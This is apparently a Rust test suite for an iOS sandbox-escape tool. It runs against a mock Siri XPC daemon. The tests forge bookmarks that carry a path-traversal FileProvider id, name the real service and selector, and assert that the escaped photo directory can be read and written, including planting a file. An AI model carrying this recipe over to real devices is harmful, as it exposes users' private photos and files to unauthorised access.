//! Tests for the on-device XPC transport, driven through the in-process
//! `siriactionsd` stand-in.
//!
//! Requires `--features mock` (the `mock_xpc` module is gated on it), so
//! `cargo test --features mock` is the command that runs this file.

#![cfg(feature = "mock")]

use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;

use hotd0g::bookmark::FP_ID_KEY;
use hotd0g::mock_xpc::{MockMode, MockSiriactionsd};
use hotd0g::transport::{Transport, TransportError};
use hotd0g::xpc_transport::{TokenClass, XpcTransport};

/// Build a security-scope bookmark carrying a FileProvider id for `item`.
///
/// Starts from a **real** `NSURL.bookmarkData()` blob (fixture) and injects the
/// `0x2070` key through the real writer, so the bytes under test are produced
/// and consumed by the same parser that ships.
fn forge_bookmark(item: &str) -> Vec<u8> {
    let base =
        hotd0g::bookmark::Bookmark::new(include_bytes!("fixtures/documents.bookmark").to_vec())
            .expect("fixture parses");
    let ident = format!("fp:/Zm9yZ2VkLWJsb2I=/com.apple.Photos.PhotosFileProvider//{item}");
    base.upsert_record(
        FP_ID_KEY,
        ident.as_bytes(),
        hotd0g::bookmark::Tag {
            type_id: 1,
            size: 1,
        },
    )
    .expect("upsert")
}

/// A throwaway directory tree, removed on drop.
struct TempTree {
    root: PathBuf,
}

impl TempTree {
    fn new(tag: &str) -> Self {
        let nanos = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0);
        let root = std::env::temp_dir().join(format!("hotd0g_xpc_{tag}_{nanos}"));
        std::fs::create_dir_all(&root).expect("create temp root");
        TempTree { root }
    }

    fn path(&self, rel: &str) -> PathBuf {
        self.root.join(rel)
    }
}

impl Drop for TempTree {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.root);
    }
}

fn transport(mock: MockSiriactionsd) -> XpcTransport {
    XpcTransport::new(Arc::new(mock))
}

/// The app's own container — the only thing the sandbox grants before the
/// escape. Items resolve relative to this.
fn own_container(tree: &TempTree) -> PathBuf {
    let own = tree.path("mobile/Containers/Data/Application/APP-UUID");
    std::fs::create_dir_all(own.join("Documents")).unwrap();
    own
}

/// Four `..` climb out of `Containers/Data/Application/APP-UUID` and into the
/// media domain — the PhotosFileProvider traversal the bug permits.
const TRAVERSAL: &str = "../../../../Media/DCIM/100APPLE";

#[tokio::test]
async fn forged_bookmark_resolves_to_claimed_path() {
    let tree = TempTree::new("positive");
    let escaped = tree.path("mobile/Media/DCIM/100APPLE");
    std::fs::create_dir_all(&escaped).unwrap();
    std::fs::write(escaped.join("IMG_0001.HEIC"), b"photo").unwrap();

    let mock = MockSiriactionsd::new(own_container(&tree))
        .with_token_class(TokenClass::ReadWrite)
        .with_mode(MockMode::Success);
    let t = transport(mock);

    let result = t
        .resolve_bookmark(&forge_bookmark(TRAVERSAL))
        .await
        .expect("resolve should succeed");

    assert_eq!(result.resolved_path, escaped.to_string_lossy());
    assert!(result.url.starts_with("file:///"));
    assert_eq!(result.token_class, "read-write");
    assert!(result.writable);
    assert_eq!(
        result.token_bytes,
        "com.apple.app-sandbox.read-write+mock-token".len()
    );
    assert_eq!(
        result.entries,
        Some(1),
        "follow-up listing should see IMG_0001.HEIC"
    );

    // Off-device the token is recorded but cannot be consumed.
    match t.consume_outcome() {
        Some(hotd0g::xpc_transport::ConsumeOutcome::NotConsumed(_)) => {}
        other => panic!("expected NotConsumed off-device, got {other:?}"),
    }
}

#[tokio::test]
async fn selector_and_service_are_the_real_ones() {
    let tree = TempTree::new("wire");
    let mock = Arc::new(MockSiriactionsd::new(own_container(&tree)));
    let t = XpcTransport::new(mock.clone());

    let _ = t.resolve_bookmark(&forge_bookmark("Documents")).await;

    let seen = mock.received();
    assert_eq!(seen.len(), 1);
    assert_eq!(seen[0].service, "com.apple.siri.VoiceShortcuts.xpc");
    assert_eq!(seen[0].selector, "resolveBookmarkData:completion:");
    assert_eq!(seen[0].target_class, "VCVoiceShortcutManagerAccessWrapper");
    assert_eq!(
        seen[0].reply_shape,
        hotd0g::xpc_transport::ReplyShape::SandboxingUrlWrapper
    );
    assert!(
        seen[0].argument.len() > 32,
        "bookmark bytes must cross intact"
    );
}

#[tokio::test]
async fn mock_in_refusal_mode_is_refused() {
    let tree = TempTree::new("negative");
    let mock = MockSiriactionsd::new(own_container(&tree)).with_mode(MockMode::Refusal);
    let t = transport(mock);

    match t.resolve_bookmark(&forge_bookmark(TRAVERSAL)).await {
        Err(TransportError::Refused(reason)) => {
            assert!(
                reason.contains("allowFileBookmarksAccess"),
                "refusal should cite the missing entitlement, got {reason:?}"
            );
        }
        other => panic!("a patched device must refuse; got {other:?}"),
    }
}

#[tokio::test]
async fn file_ops_work_against_the_escaped_container() {
    let tree = TempTree::new("roundtrip");
    let own = own_container(&tree);
    let escaped = tree.path("mobile/Media/DCIM/100APPLE");
    std::fs::create_dir_all(&escaped).unwrap();
    std::fs::write(escaped.join("seed.txt"), b"0123456789").unwrap();

    let t = transport(MockSiriactionsd::new(own));
    let resolved = t
        .resolve_bookmark(&forge_bookmark(TRAVERSAL))
        .await
        .expect("resolve");

    let base = Path::new(&resolved.resolved_path);

    let probe = t.probe_path(&resolved.resolved_path).await.expect("probe");
    assert!(probe.exists && probe.is_dir && probe.readable && probe.listable);
    assert_eq!(probe.entry_count, Some(1));
    assert!(probe.mode_string.starts_with('d'));

    let ranged = t
        .read_file(&base.join("seed.txt").to_string_lossy(), 2, 3)
        .await
        .expect("ranged read");
    assert_eq!(ranged, b"234");

    let written = base.join("planted.txt").to_string_lossy().to_string();
    t.write_file(&written, b"escaped").await.expect("write");
    assert_eq!(std::fs::read(&written).unwrap(), b"escaped");

    let back = t.read_file(&written, 0, 1024).await.expect("read back");
    assert_eq!(back, b"escaped");
}

#[tokio::test]
async fn wedged_daemon_times_out() {
    let tree = TempTree::new("timeout");
    let mock = MockSiriactionsd::new(own_container(&tree))
        .with_mode(MockMode::Timeout)
        .with_timeout_delay(Duration::from_millis(500));
    let t = transport(mock).with_timeout(Duration::from_millis(40));

    match t.resolve_bookmark(&forge_bookmark(TRAVERSAL)).await {
        Err(TransportError::Timeout(ms)) => assert_eq!(ms, 40),
        other => panic!("expected Timeout(40), got {other:?}"),
    }
}

#[tokio::test]
async fn token_wire_roundtrip_preserves_class_and_bytes() {
    let token = hotd0g::xpc_transport::SandboxToken::new(
        TokenClass::Exception,
        b"com.apple.app-sandbox.read-write:deadbeef".to_vec(),
    );
    let wire = token.to_wire();
    assert!(wire.starts_with("exception:"));
    let parsed = hotd0g::xpc_transport::SandboxToken::from_wire(&wire).expect("decode");
    assert_eq!(parsed, token);
    assert!(parsed.class.is_writable());
    assert!(hotd0g::xpc_transport::SandboxToken::from_wire("bogus:x").is_none());
}
